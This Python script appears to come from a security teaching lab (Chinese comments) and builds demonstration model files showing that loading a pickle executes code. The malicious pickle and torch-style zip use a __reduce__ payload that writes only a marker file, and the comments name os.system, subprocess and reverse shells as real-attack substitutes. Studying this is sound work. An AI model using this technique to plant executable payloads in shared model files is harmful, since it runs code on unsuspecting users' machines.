#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Lab01 步骤 1：构造安全/恶意模型工件（仅写入标记文件，无破坏性载荷）。

生成：
  artifacts/benign.pt          普通 pickle 字典
  artifacts/evil.pt            带 __reduce__ 的恶意 pickle（写入 PWNED.txt）
  artifacts/evil_model.bin     模仿 torch.save 的 zip 容器（archive/data.pkl）
  artifacts/evil_model.safetensors  对照组：safetensors 只能存张量，无法直接放代码
"""
import json
import os
import pickle
import struct
import sys
import zipfile

try:  # Windows 控制台中文输出
    sys.stdout.reconfigure(encoding="utf-8")
    sys.stderr.reconfigure(encoding="utf-8")
except Exception:  # noqa: BLE001
    pass

HERE = os.path.dirname(os.path.abspath(__file__))
ART = os.path.join(HERE, "artifacts")

# 纯 Python 载荷：写入标记文件。真实攻击常换成 os.system / subprocess / 反弹 shell。
MARKER_CODE = "open('PWNED.txt','w',encoding='utf-8').write('PWNED_BY_PICKLE')"


class RCEPayload:
    """一个看似正常的“模型配置”对象，实际在反序列化时执行代码。

    真实攻击中 __reduce__ 会返回 (os.system, (...)) / (subprocess.Popen, (...)) /
    (builtins.eval, (...))，甚至通过 STACK_GLOBAL 隐藏模块名。此处仅写入
    一个标记文件，用于课堂验证“反序列化即代码执行”。
    """

    def __init__(self, note="benign-looking config"):
        self.note = note

    def __reduce__(self):
        return (exec, (MARKER_CODE,))


def write_benign():
    data = {"model_type": "demo", "hidden_size": 128, "layers": 2}
    with open(os.path.join(ART, "benign.pt"), "wb") as f:
        pickle.dump(data, f)
    print("[+] artifacts/benign.pt")


def write_evil():
    with open(os.path.join(ART, "evil.pt"), "wb") as f:
        pickle.dump(RCEPayload(), f, protocol=4)
    print("[+] artifacts/evil.pt")


def write_evil_torch_zip():
    """torch.save 的 .bin/.pt 本质是 zip：archive/data.pkl + archive/version + 张量文件。"""
    payload = pickle.dumps(RCEPayload("fake-tensor"), protocol=4)
    path = os.path.join(ART, "evil_model.bin")
    with zipfile.ZipFile(path, "w", zipfile.ZIP_STORED) as z:
        z.writestr("archive/data.pkl", payload)
        z.writestr("archive/version", "3\n")
        z.writestr("archive/byteorder", "little")
        z.writestr("archive/data/0", b"\x00" * 64)  # 假张量
    print("[+] artifacts/evil_model.bin (torch-like zip)")


def write_control_safetensors():
    """safetensors 只包含 header(JSON) + 原始张量字节，没有可执行对象。"""
    header = {
        "__metadata__": {"format": "pt", "note": "control group"},
        "weight": {"dtype": "F32", "shape": [2, 2], "data_offsets": [0, 16]},
    }
    hjson = json.dumps(header, separators=(",", ":")).encode("utf-8")
    path = os.path.join(ART, "evil_model.safetensors")
    with open(path, "wb") as f:
        f.write(struct.pack("<Q", len(hjson)))
        f.write(hjson)
        f.write(struct.pack("<4f", 0.0, 1.0, 2.0, 3.0))
    print("[+] artifacts/evil_model.safetensors (control group)")


def main():
    os.makedirs(ART, exist_ok=True)
    write_benign()
    write_evil()
    write_evil_torch_zip()
    write_control_safetensors()
    print("\n注意：evil.pt / evil_model.bin 是“故意恶意”的教学样本，只应在本实验沙箱内使用。")


if __name__ == "__main__":
    main()
